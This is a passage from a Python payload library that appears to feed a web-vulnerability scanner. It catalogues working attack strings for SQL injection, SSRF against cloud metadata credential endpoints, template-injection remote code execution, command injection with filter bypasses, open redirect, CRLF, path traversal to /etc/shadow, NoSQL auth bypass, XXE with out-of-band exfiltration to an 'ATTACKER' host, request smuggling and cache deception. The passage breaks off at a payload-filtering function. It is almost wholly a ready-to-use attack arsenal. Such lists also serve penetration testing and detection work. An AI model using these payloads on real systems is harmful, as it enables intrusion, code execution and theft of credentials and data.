    {"payload": "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--", "bypass": "extractvalue", "waf": 2},
    {"payload": "' AND UPDATEXML(1,CONCAT(0x7e,version()),1)--", "bypass": "updatexml", "waf": 2},
]

SQLI_ALL = SQLI_ERROR + SQLI_UNION + SQLI_TIME + SQLI_BLIND + SQLI_STACKED + SQLI_SECOND_ORDER + SQLI_WAF_BYPASS


# ══════════════════════════════════════════════════════════════
# SSRF PAYLOADS (50+)
# ══════════════════════════════════════════════════════════════

SSRF_PAYLOADS = [
    # Cloud metadata
    {"payload": "http://169.254.169.254/latest/meta-data/", "target": "aws", "type": "metadata"},
    {"payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "target": "aws_iam", "type": "metadata"},
    {"payload": "http://169.254.169.254/latest/user-data/", "target": "aws_userdata", "type": "metadata"},
    {"payload": "http://metadata.google.internal/computeMetadata/v1/", "target": "gcp", "type": "metadata"},
    {"payload": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "target": "gcp_token", "type": "metadata"},
    {"payload": "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "target": "azure", "type": "metadata"},
    {"payload": "http://169.254.169.254/metadata/v1/", "target": "digitalocean", "type": "metadata"},
    {"payload": "http://100.100.100.200/latest/meta-data/", "target": "alibaba", "type": "metadata"},
    # Internal services
    {"payload": "http://127.0.0.1/", "target": "localhost", "type": "internal"},
    {"payload": "http://127.0.0.1:22/", "target": "ssh", "type": "internal"},
    {"payload": "http://127.0.0.1:3306/", "target": "mysql", "type": "internal"},
    {"payload": "http://127.0.0.1:6379/", "target": "redis", "type": "internal"},
    {"payload": "http://127.0.0.1:9200/", "target": "elasticsearch", "type": "internal"},
    {"payload": "http://127.0.0.1:27017/", "target": "mongodb", "type": "internal"},
    {"payload": "http://127.0.0.1:2375/version", "target": "docker", "type": "internal"},
    {"payload": "http://127.0.0.1:10250/pods", "target": "kubelet", "type": "internal"},
    {"payload": "http://127.0.0.1:8500/v1/agent/self", "target": "consul", "type": "internal"},
    {"payload": "http://127.0.0.1:8200/v1/sys/health", "target": "vault", "type": "internal"},
    # Protocol tricks
    {"payload": "file:///etc/passwd", "target": "local_file", "type": "protocol"},
    {"payload": "file:///c:/windows/win.ini", "target": "local_file_win", "type": "protocol"},
    {"payload": "dict://127.0.0.1:6379/info", "target": "redis_dict", "type": "protocol"},
    {"payload": "gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0ainfo%0d%0a", "target": "redis_gopher", "type": "protocol"},
    {"payload": "gopher://127.0.0.1:25/_EHLO%20evil.com", "target": "smtp_gopher", "type": "protocol"},
    # IP obfuscation
    {"payload": "http://0x7f000001/", "target": "localhost_hex", "type": "bypass"},
    {"payload": "http://2130706433/", "target": "localhost_decimal", "type": "bypass"},
    {"payload": "http://0177.0.0.1/", "target": "localhost_octal", "type": "bypass"},
    {"payload": "http://0/", "target": "zero_ip", "type": "bypass"},
    {"payload": "http://[::1]/", "target": "ipv6_loopback", "type": "bypass"},
    {"payload": "http://[0:0:0:0:0:ffff:127.0.0.1]/", "target": "ipv6_mapped", "type": "bypass"},
    {"payload": "http://127.1/", "target": "short_ip", "type": "bypass"},
    {"payload": "http://127.0.0.1.nip.io/", "target": "dns_rebind", "type": "bypass"},
    {"payload": "http://localtest.me/", "target": "dns_alias", "type": "bypass"},
    {"payload": "http://spoofed.burpcollaborator.net/", "target": "dns_rebind_burp", "type": "bypass"},
    # Redirect-based SSRF
    {"payload": "https://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/", "target": "redirect_aws", "type": "redirect"},
    # URL parsing confusion
    {"payload": "http://evil.com@169.254.169.254/", "target": "url_userinfo", "type": "parser_confusion"},
    {"payload": "http://169.254.169.254#@evil.com/", "target": "url_fragment", "type": "parser_confusion"},
    {"payload": "http://169.254.169.254%0d%0a.evil.com/", "target": "crlf_domain", "type": "parser_confusion"},
    {"payload": "http://169.254.169.254\\@evil.com/", "target": "backslash_trick", "type": "parser_confusion"},
    # DNS rebinding for SSRF
    {"payload": "http://1.1.1.1&@169.254.169.254/latest/", "target": "amp_trick", "type": "parser_confusion"},
    {"payload": "http://169.254.169.254:80@evil.com/", "target": "port_trick", "type": "parser_confusion"},
    {"payload": "http://169.254.169.254%00.evil.com/", "target": "null_byte", "type": "parser_confusion"},
]


# ══════════════════════════════════════════════════════════════
# SSTI PAYLOADS (50+)
# ══════════════════════════════════════════════════════════════

SSTI_PAYLOADS = [
    # Detection / Polyglot
    {"payload": "{{7*7}}", "engine": "generic", "expected": "49", "type": "detect"},
    {"payload": "${7*7}", "engine": "generic", "expected": "49", "type": "detect"},
    {"payload": "#{7*7}", "engine": "generic", "expected": "49", "type": "detect"},
    {"payload": "<%= 7*7 %>", "engine": "erb", "expected": "49", "type": "detect"},
    {"payload": "{7*7}", "engine": "generic", "expected": "49", "type": "detect"},
    {"payload": "{{7*'7'}}", "engine": "jinja2_vs_twig", "expected": "7777777/49", "type": "detect"},
    {"payload": "{{config}}", "engine": "jinja2", "expected": "config_obj", "type": "detect"},
    # Jinja2 (Python/Flask)
    {"payload": "{{config.items()}}", "engine": "jinja2", "type": "info_disclosure"},
    {"payload": "{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}", "engine": "jinja2", "type": "rce"},
    {"payload": "{{''.__class__.__mro__[2].__subclasses__()}}", "engine": "jinja2", "type": "class_enum"},
    {"payload": "{% for x in ().__class__.__base__.__subclasses__() %}{% if 'warning' in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{% endif %}{% endfor %}", "engine": "jinja2", "type": "rce"},
    {"payload": "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", "engine": "jinja2", "type": "rce"},
    {"payload": "{{lipsum.__globals__['os'].popen('id').read()}}", "engine": "jinja2", "type": "rce"},
    {"payload": "{{cycler.__init__.__globals__.os.popen('id').read()}}", "engine": "jinja2", "type": "rce"},
    # Twig (PHP)
    {"payload": "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}", "engine": "twig_v1", "type": "rce"},
    {"payload": "{{['id']|filter('system')}}", "engine": "twig_v3", "type": "rce"},
    {"payload": "{{app.request.server.all|join(',')}}", "engine": "twig", "type": "info_disclosure"},
    {"payload": "{{_self.env.display('id'|filter('system'))}}", "engine": "twig", "type": "rce"},
    # Freemarker (Java)
    {"payload": "${\"freemarker.template.utility.Execute\"?new()(\"id\")}", "engine": "freemarker", "type": "rce"},
    {"payload": "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", "engine": "freemarker", "type": "rce"},
    {"payload": "[#assign ex='freemarker.template.utility.Execute'?new()]${ex('id')}", "engine": "freemarker", "type": "rce"},
    # Velocity (Java)
    {"payload": "#set($x='')##\n#set($rt=$x.class.forName('java.lang.Runtime'))##\n#set($chr=$x.class.forName('java.lang.Character'))##\n#set($str=$x.class.forName('java.lang.String'))##", "engine": "velocity", "type": "rce"},
    # Thymeleaf (Java)
    {"payload": "${T(java.lang.Runtime).getRuntime().exec('id')}", "engine": "thymeleaf", "type": "rce"},
    {"payload": "__${T(java.lang.Runtime).getRuntime().exec('id')}__", "engine": "thymeleaf", "type": "rce"},
    # Mako (Python)
    {"payload": "${self.module.cache.util.os.popen('id').read()}", "engine": "mako", "type": "rce"},
    {"payload": "<%import os%>${os.popen('id').read()}", "engine": "mako", "type": "rce"},
    # Smarty (PHP)
    {"payload": "{php}echo `id`;{/php}", "engine": "smarty", "type": "rce"},
    {"payload": "{system('id')}", "engine": "smarty", "type": "rce"},
    # Pebble (Java)
    {"payload": '{% set cmd = "id" %}{% set runtime = beans.get("java.lang.Runtime").getMethod("exec","".getClass()).invoke(beans.get("java.lang.Runtime").getMethod("getRuntime").invoke(null),cmd) %}{{runtime}}', "engine": "pebble", "type": "rce"},
    # Handlebars / Mustache
    {"payload": "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push \"return require('child_process').execSync('id');\"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}", "engine": "handlebars", "type": "rce"},
    # Nunjucks
    {"payload": "{{range.constructor('return global.process.mainModule.require(`child_process`).execSync(`id`)')()}}", "engine": "nunjucks", "type": "rce"},
    # EJS
    {"payload": "<%= global.process.mainModule.require('child_process').execSync('id').toString() %>", "engine": "ejs", "type": "rce"},
    # Tornado (Python)
    {"payload": "{%import os%}{{os.popen('id').read()}}", "engine": "tornado", "type": "rce"},
    # Jade/Pug
    {"payload": "#{global.process.mainModule.require('child_process').execSync('id')}", "engine": "pug", "type": "rce"},
    # Django
    {"payload": "{% debug %}", "engine": "django", "type": "info_disclosure"},
    {"payload": "{{settings.SECRET_KEY}}", "engine": "django", "type": "info_disclosure"},
    # Golang
    {"payload": "{{.}}", "engine": "golang", "type": "detect"},
    {"payload": "{{printf \"%s\" .}}", "engine": "golang", "type": "detect"},
]


# ══════════════════════════════════════════════════════════════
# COMMAND INJECTION PAYLOADS (50+)
# ══════════════════════════════════════════════════════════════

CMDI_PAYLOADS = [
    {"payload": ";id", "os": "linux", "type": "semicolon"},
    {"payload": "|id", "os": "linux", "type": "pipe"},
    {"payload": "||id", "os": "linux", "type": "or"},
    {"payload": "&&id", "os": "linux", "type": "and"},
    {"payload": "`id`", "os": "linux", "type": "backtick"},
    {"payload": "$(id)", "os": "linux", "type": "subshell"},
    {"payload": ";whoami", "os": "linux", "type": "semicolon"},
    {"payload": "|whoami", "os": "linux", "type": "pipe"},
    {"payload": "&whoami", "os": "both", "type": "background"},
    {"payload": "|| whoami", "os": "linux", "type": "or_space"},
    {"payload": "&& whoami", "os": "linux", "type": "and_space"},
    {"payload": "\nid", "os": "linux", "type": "newline"},
    {"payload": "\r\nid", "os": "linux", "type": "crlf"},
    {"payload": ";cat /etc/passwd", "os": "linux", "type": "file_read"},
    {"payload": "|cat /etc/passwd", "os": "linux", "type": "file_read"},
    {"payload": "& type C:\\windows\\win.ini", "os": "windows", "type": "file_read"},
    {"payload": "| type C:\\windows\\win.ini", "os": "windows", "type": "file_read"},
    {"payload": "; ping -c 3 127.0.0.1", "os": "linux", "type": "ping"},
    {"payload": "& ping -n 3 127.0.0.1", "os": "windows", "type": "ping"},
    {"payload": "$(sleep 5)", "os": "linux", "type": "time_based", "delay": 5},
    {"payload": "| sleep 5", "os": "linux", "type": "time_based", "delay": 5},
    {"payload": "& timeout /t 5", "os": "windows", "type": "time_based", "delay": 5},
    {"payload": '; echo "cmdi_test"', "os": "linux", "type": "echo"},
    {"payload": '| echo "cmdi_test"', "os": "linux", "type": "echo"},
    # WAF bypass variants
    {"payload": ";{cat,/etc/passwd}", "os": "linux", "type": "brace_bypass", "waf": 2},
    {"payload": ";cat${IFS}/etc/passwd", "os": "linux", "type": "ifs_bypass", "waf": 2},
    {"payload": ";cat$IFS/etc/passwd", "os": "linux", "type": "ifs_bypass", "waf": 2},
    {"payload": ";c'a't /etc/passwd", "os": "linux", "type": "quote_bypass", "waf": 2},
    {"payload": ';c"a"t /etc/passwd', "os": "linux", "type": "dquote_bypass", "waf": 2},
    {"payload": ";ca\\t /etc/passwd", "os": "linux", "type": "backslash_bypass", "waf": 2},
    {"payload": ";/???/??t /???/??????", "os": "linux", "type": "glob_bypass", "waf": 3},
    {"payload": ";$(printf '\\x63\\x61\\x74') /etc/passwd", "os": "linux", "type": "hex_bypass", "waf": 3},
    {"payload": ";w]h[o]a[m]i", "os": "linux", "type": "bracket_bypass", "waf": 3},
    {"payload": "$({cat,/etc/passwd})", "os": "linux", "type": "brace_subshell", "waf": 3},
]


# ══════════════════════════════════════════════════════════════
# OPEN REDIRECT PAYLOADS (30+)
# ══════════════════════════════════════════════════════════════

OPEN_REDIRECT_PAYLOADS = [
    {"payload": "https://evil.com", "type": "direct"},
    {"payload": "//evil.com", "type": "protocol_relative"},
    {"payload": "/\\evil.com", "type": "backslash"},
    {"payload": "///evil.com", "type": "triple_slash"},
    {"payload": "https:evil.com", "type": "missing_slashes"},
    {"payload": "//evil.com/%2f..", "type": "encoded_traversal"},
    {"payload": "////evil.com", "type": "quad_slash"},
    {"payload": "https://evil.com@legit.com", "type": "at_sign"},
    {"payload": "javascript:alert(1)", "type": "javascript_proto"},
    {"payload": "data:text/html,<script>alert(1)</script>", "type": "data_uri"},
    {"payload": "/redirect?url=https://evil.com", "type": "param_redirect"},
    {"payload": "https://legit.com.evil.com", "type": "subdomain_trick"},
    {"payload": "https://evil.com#legit.com", "type": "fragment_trick"},
    {"payload": "https://evil.com?legit.com", "type": "query_trick"},
    {"payload": "/%0d/evil.com", "type": "cr_injection"},
    {"payload": "/%09/evil.com", "type": "tab_injection"},
    {"payload": "/evil.com", "type": "path_injection"},
    {"payload": ".evil.com", "type": "dot_prefix"},
    {"payload": "https://evil。com", "type": "unicode_dot"},
    {"payload": "https://evіl.com", "type": "homograph"},  # Cyrillic і
    {"payload": "\\\\evil.com", "type": "unc_path"},
    {"payload": "https://evil.com%00.legit.com", "type": "null_byte"},
    {"payload": "https://evil.com%E3%80%82legit.com", "type": "fullwidth_dot"},
    {"payload": "〱evil.com", "type": "cjk_trick"},
    {"payload": "ht\ttps://evil.com", "type": "tab_in_scheme"},
    {"payload": "https://evil.com\\@legit.com", "type": "backslash_at"},
    {"payload": "https://legit.com%252f@evil.com", "type": "double_encode"},
    {"payload": "//evil%E3%80%82com", "type": "fullwidth_dot_v2"},
    {"payload": "https://legit.com%40evil.com", "type": "encoded_at"},
    {"payload": "/%5cevil.com", "type": "encoded_backslash"},
]


# ══════════════════════════════════════════════════════════════
# CRLF INJECTION PAYLOADS (30+)
# ══════════════════════════════════════════════════════════════

CRLF_PAYLOADS = [
    {"payload": "%0d%0aX-Injected: true", "type": "header_injection"},
    {"payload": "%0d%0aSet-Cookie: evil=1", "type": "cookie_injection"},
    {"payload": "%0d%0a%0d%0a<script>alert(1)</script>", "type": "body_injection"},
    {"payload": "%0aX-Injected: true", "type": "lf_only"},
    {"payload": "%0dX-Injected: true", "type": "cr_only"},
    {"payload": "\\r\\nX-Injected: true", "type": "literal_escape"},
    {"payload": "%E5%98%8A%E5%98%8DX-Injected: true", "type": "unicode_crlf"},
    {"payload": "%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>CRLF</h1>", "type": "response_split"},
    {"payload": "%0d%0aLocation: https://evil.com", "type": "redirect_injection"},
    {"payload": "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0a", "type": "response_splitting"},
    {"payload": "%0d%0aAccess-Control-Allow-Origin: *", "type": "cors_injection"},
    {"payload": "%0d%0aX-Forwarded-For: 127.0.0.1", "type": "ip_spoof"},
    {"payload": "%0d%0aTransfer-Encoding: chunked", "type": "te_injection"},
    {"payload": "%0d%0a%0d%0a{\"injected\":true}", "type": "json_injection"},
    {"payload": "%0d%0aX-XSS-Protection: 0", "type": "xss_protection_disable"},
    {"payload": "\r\nX-Injected: true", "type": "raw_crlf"},
    {"payload": "%E5%98%8A%E5%98%8DSet-Cookie: evil=1", "type": "unicode_cookie"},
    {"payload": "%0d%20%0aX-Injected: true", "type": "space_between"},
    {"payload": "%0d%0a%20X-Injected: true", "type": "space_after"},
    {"payload": "%c0%8d%c0%8aX-Injected: true", "type": "overlong_utf8"},
    {"payload": "%0d%0aContent-Security-Policy: default-src 'none'", "type": "csp_injection"},
    {"payload": "%0d%0aStrict-Transport-Security: max-age=0", "type": "hsts_disable"},
    {"payload": "%0d%0aX-Content-Type-Options: nosniff", "type": "header_add"},
    {"payload": "%250d%250aX-Injected: true", "type": "double_encoded"},
    {"payload": "%%0d0d%%0a0aX-Injected: true", "type": "double_percent"},
    {"payload": "%0d%0a%0d%0a<img src=x onerror=alert(1)>", "type": "xss_via_crlf"},
    {"payload": "%0d%0aLink: <https://evil.com>; rel=preload", "type": "link_injection"},
    {"payload": "%0d%0aRefresh: 0;url=https://evil.com", "type": "refresh_redirect"},
    {"payload": "%0d%0aX-Forwarded-Host: evil.com", "type": "host_injection"},
    {"payload": "%0d%0aVary: Evil", "type": "cache_poison_vary"},
]


# ══════════════════════════════════════════════════════════════
# PATH TRAVERSAL PAYLOADS (30+)
# ══════════════════════════════════════════════════════════════

PATH_TRAVERSAL_PAYLOADS = [
    {"payload": "../../../etc/passwd", "os": "linux", "type": "basic"},
    {"payload": "..\\..\\..\\windows\\win.ini", "os": "windows", "type": "basic"},
    {"payload": "....//....//....//etc/passwd", "os": "linux", "type": "double_dot"},
    {"payload": "..%2f..%2f..%2fetc%2fpasswd", "os": "linux", "type": "encoded"},
    {"payload": "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "os": "linux", "type": "full_encoded"},
    {"payload": "..%252f..%252f..%252fetc%252fpasswd", "os": "linux", "type": "double_encoded"},
    {"payload": "..%c0%af..%c0%af..%c0%afetc/passwd", "os": "linux", "type": "overlong_utf8"},
    {"payload": "..%c1%1c..%c1%1c..%c1%1cetc/passwd", "os": "linux", "type": "overlong_utf8_v2"},
    {"payload": "/etc/passwd", "os": "linux", "type": "absolute"},
    {"payload": "C:\\windows\\win.ini", "os": "windows", "type": "absolute"},
    {"payload": "....\\\\....\\\\....\\\\etc\\\\passwd", "os": "linux", "type": "double_backslash"},
    {"payload": "..%00/etc/passwd", "os": "linux", "type": "null_byte"},
    {"payload": "../../../etc/passwd%00.jpg", "os": "linux", "type": "null_byte_ext"},
    {"payload": "..././..././..././etc/passwd", "os": "linux", "type": "recursive_strip"},
    {"payload": "..\\..\\..\\.\\etc\\passwd", "os": "linux", "type": "mixed_separator"},
    {"payload": "..\\../..\\../..\\../etc/passwd", "os": "linux", "type": "alternating"},
    {"payload": "/proc/self/environ", "os": "linux", "type": "proc"},
    {"payload": "/proc/self/cmdline", "os": "linux", "type": "proc"},
    {"payload": "/proc/self/fd/0", "os": "linux", "type": "proc_fd"},
    {"payload": "/etc/shadow", "os": "linux", "type": "sensitive_file"},
    {"payload": "/etc/hosts", "os": "linux", "type": "sensitive_file"},
    {"payload": "C:\\boot.ini", "os": "windows", "type": "sensitive_file"},
    {"payload": "C:\\Windows\\System32\\drivers\\etc\\hosts", "os": "windows", "type": "sensitive_file"},
    {"payload": "\\\\localhost\\c$\\windows\\win.ini", "os": "windows", "type": "unc"},
    {"payload": "file:///etc/passwd", "os": "linux", "type": "file_uri"},
    {"payload": "php://filter/convert.base64-encode/resource=index.php", "os": "php", "type": "php_wrapper"},
    {"payload": "php://input", "os": "php", "type": "php_wrapper"},
    {"payload": "expect://id", "os": "php", "type": "php_wrapper"},
    {"payload": "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==", "os": "php", "type": "php_wrapper"},
    {"payload": "\uff0e\uff0e\uff0f\uff0e\uff0e\uff0fetc\uff0fpasswd", "os": "linux", "type": "fullwidth"},
]


# ══════════════════════════════════════════════════════════════
# NoSQL INJECTION PAYLOADS (20+)
# ══════════════════════════════════════════════════════════════

NOSQL_PAYLOADS = [
    {"payload": '{"$gt":""}', "db": "mongodb", "type": "operator_injection"},
    {"payload": '{"$ne":""}', "db": "mongodb", "type": "not_equal"},
    {"payload": '{"$regex":".*"}', "db": "mongodb", "type": "regex"},
    {"payload": '{"$where":"sleep(5000)"}', "db": "mongodb", "type": "js_injection", "delay": 5},
    {"payload": '{"$where":"this.password.match(/.*/)"}', "db": "mongodb", "type": "js_data_extract"},
    {"payload": "[$ne]=1", "type": "php_array_operator"},
    {"payload": "username[$gt]=&password[$gt]=", "db": "mongodb", "type": "auth_bypass"},
    {"payload": "username[$ne]=invalid&password[$ne]=invalid", "db": "mongodb", "type": "auth_bypass"},
    {"payload": "username[$regex]=^admin&password[$gt]=", "db": "mongodb", "type": "regex_bypass"},
    {"payload": '{"username":{"$gt":""},"password":{"$gt":""}}', "db": "mongodb", "type": "json_bypass"},
    {"payload": "username=admin&password[$regex]=.*", "db": "mongodb", "type": "param_regex"},
    {"payload": '{"$or":[{"username":"admin"},{"username":"root"}]}', "db": "mongodb", "type": "or_bypass"},
    {"payload": "true, $where: '1 == 1'", "db": "mongodb", "type": "where_always"},
    {"payload": "'; return true; var x='", "db": "mongodb", "type": "js_return"},
    {"payload": "\\'; return true; //", "db": "mongodb", "type": "js_comment"},
    {"payload": '{"$lookup":{"from":"users","localField":"_id","foreignField":"_id","as":"x"}}', "db": "mongodb", "type": "aggregation"},
    {"payload": "username[$exists]=true", "db": "mongodb", "type": "exists"},
    {"payload": "password[$in][]=%00&password[$in][]=admin", "db": "mongodb", "type": "in_operator"},
    {"payload": '{"$comment":"test"}', "db": "mongodb", "type": "comment"},
    {"payload": "username[$nin][]=admin", "db": "mongodb", "type": "nin"},
]


# ══════════════════════════════════════════════════════════════
# XXE PAYLOADS (20+)
# ══════════════════════════════════════════════════════════════

XXE_PAYLOADS = [
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', "type": "basic_file_read"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>', "type": "windows_file_read"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>', "type": "ssrf_aws"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:22">]><foo>&xxe;</foo>', "type": "ssrf_internal"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/evil.dtd"> %xxe;]><foo></foo>', "type": "oob_exfil"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><foo>&xxe;</foo>', "type": "php_filter"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>', "type": "php_expect"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///dev/random">]><foo>&xxe;</foo>', "type": "dos"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]><foo>&lol3;</foo>', "type": "billion_laughs"},
    {"payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "/etc/shadow">]><foo>&xxe;</foo>', "type": "shadow_file"},
    # SVG XXE
    {"payload": '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg><text>&xxe;</text></svg>', "type": "svg_xxe"},
    # XLSX/DOCX XXE
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Relationships>&xxe;</Relationships>', "type": "ooxml_xxe"},
    # XInclude
    {"payload": '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>', "type": "xinclude"},
    # Parameter entity
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://ATTACKER/?x=%file;\'>">%eval;%exfil;]>', "type": "parameter_entity"},
    # UTF-7 XXE
    {"payload": '<?xml version="1.0" encoding="UTF-7"?>+ADw-!DOCTYPE foo +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-foo+AD4-+ACY-xxe;+ADw-/foo+AD4-', "type": "utf7_xxe"},
    # JSON to XML conversion
    {"payload": '{"foo":"<!DOCTYPE xxe [<!ENTITY xxe SYSTEM \\"file:///etc/passwd\\">]><x>&xxe;</x>"}', "type": "json_xml_confusion"},
    # SOAP XXE
    {"payload": '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo></soapenv:Body></soapenv:Envelope>', "type": "soap_xxe"},
    # RSS XXE
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><rss version="2.0"><channel><title>&xxe;</title></channel></rss>', "type": "rss_xxe"},
    # Blind XXE via error
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///nonexistent">%xxe;]><foo></foo>', "type": "error_based"},
    {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:http://ATTACKER/evil.jar!/test">]><foo>&xxe;</foo>', "type": "jar_protocol"},
]


# ══════════════════════════════════════════════════════════════
# REQUEST SMUGGLING PAYLOADS (20+)
# ══════════════════════════════════════════════════════════════

SMUGGLING_PAYLOADS = [
    {"payload": "Content-Length: 0\r\nTransfer-Encoding: chunked", "variant": "CL.TE", "type": "header"},
    {"payload": "Transfer-Encoding: chunked\r\nContent-Length: 999", "variant": "TE.CL", "type": "header"},
    {"payload": "Content-Length: 0\r\nTransfer-Encoding:  chunked", "variant": "TE.0_space", "type": "obfuscation"},
    {"payload": "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity", "variant": "TE.TE_double", "type": "obfuscation"},
    {"payload": "Transfer-Encoding:\tchunked", "variant": "TE.0_tab", "type": "obfuscation"},
    {"payload": "Transfer-Encoding: Chunked", "variant": "TE.0_case", "type": "obfuscation"},
    {"payload": " Transfer-Encoding: chunked", "variant": "TE.0_leading_space", "type": "obfuscation"},
    {"payload": "Transfer-Encoding: chunked\r\nTransfer-encoding: x", "variant": "TE.TE_dup", "type": "obfuscation"},
    {"payload": "Transfer-Encoding: chunk\x00ed", "variant": "TE.0_null", "type": "obfuscation"},
    {"payload": "Transfer-Encoding:\xc2\xa0chunked", "variant": "TE.0_utf8_space", "type": "obfuscation"},
    {"payload": "Transfer-Encoding:\r\n chunked", "variant": "TE.0_line_fold", "type": "obfuscation"},
    {"payload": "0\r\n\r\nGET /smuggled HTTP/1.1\r\nHost: target\r\n\r\n", "variant": "CL.TE_body", "type": "body"},
    {"payload": "GET /smuggled HTTP/1.1\r\nHost: target\r\n\r\n", "variant": "TE.CL_body", "type": "body"},
    {"payload": "X: X\r\nTransfer-Encoding: chunked", "variant": "TE.0_after_header", "type": "obfuscation"},
    {"payload": "Content-Length: 0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n", "variant": "CL.0_overflow", "type": "body"},
    {"payload": "GET / HTTP/1.1\r\nHost: target\r\nContent-Length: 0\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nGPOST\r\n0\r\n\r\n", "variant": "CL.TE_gpost", "type": "full_request"},
    {"payload": "Connection: keep-alive\r\nTransfer-Encoding: chunked", "variant": "keepalive_te", "type": "connection"},
    {"payload": "Foo: bar\r\n Transfer-Encoding: chunked", "variant": "TE.0_obs_fold", "type": "obfuscation"},
    {"payload": "Transfer-Encoding: chunked\r\nContent-Length: 0\r\nConnection: keep-alive", "variant": "TE.CL_keepalive", "type": "full_request"},
    {"payload": "Transfer-encoding: cow\r\nContent-Length: 0", "variant": "invalid_te", "type": "obfuscation"},
]


# ══════════════════════════════════════════════════════════════
# CACHE DECEPTION PAYLOADS (20+)
# ══════════════════════════════════════════════════════════════

CACHE_DECEPTION_PAYLOADS = [
    {"payload": "/account/nonexistent.css", "type": "extension_append", "ext": ".css"},
    {"payload": "/account/nonexistent.js", "type": "extension_append", "ext": ".js"},
    {"payload": "/account/nonexistent.png", "type": "extension_append", "ext": ".png"},
    {"payload": "/account/nonexistent.jpg", "type": "extension_append", "ext": ".jpg"},
    {"payload": "/account/nonexistent.svg", "type": "extension_append", "ext": ".svg"},
    {"payload": "/account/nonexistent.json", "type": "extension_append", "ext": ".json"},
    {"payload": "/account;nonexistent.css", "type": "delimiter_semicolon"},
    {"payload": "/account%23nonexistent.css", "type": "delimiter_hash"},
    {"payload": "/account%3Fnonexistent.css", "type": "delimiter_question"},
    {"payload": "/account%00nonexistent.css", "type": "delimiter_null"},
    {"payload": "/account/..%2fnonexistent.css", "type": "normalization"},
    {"payload": "/account/%2e%2e/nonexistent.css", "type": "normalization"},
    {"payload": "/account/.css", "type": "dot_extension"},
    {"payload": "/account/;.css", "type": "semicolon_ext"},
    {"payload": "/account%2fnonexistent.css", "type": "encoded_slash"},
    {"payload": "X-Forwarded-Host: evil.com", "type": "poison_header"},
    {"payload": "X-Original-URL: /admin", "type": "poison_url"},
    {"payload": "X-Forwarded-Scheme: nothttps", "type": "poison_scheme"},
    {"payload": "X-Forwarded-Port: 1337", "type": "poison_port"},
    {"payload": "X-Host: evil.com", "type": "poison_host"},
    {"payload": "/static/../account", "type": "path_confusion"},
    {"payload": "/account/x/../y.css", "type": "path_dot_dot"},
]


# ══════════════════════════════════════════════════════════════
# UTILITY FUNCTIONS
# ══════════════════════════════════════════════════════════════

def get_payloads(category: str, waf_level: int = None, db: str = None,
                 os_type: str = None, engine: str = None) -> list:
    """
    Get payloads by category with optional filtering.

    Args:
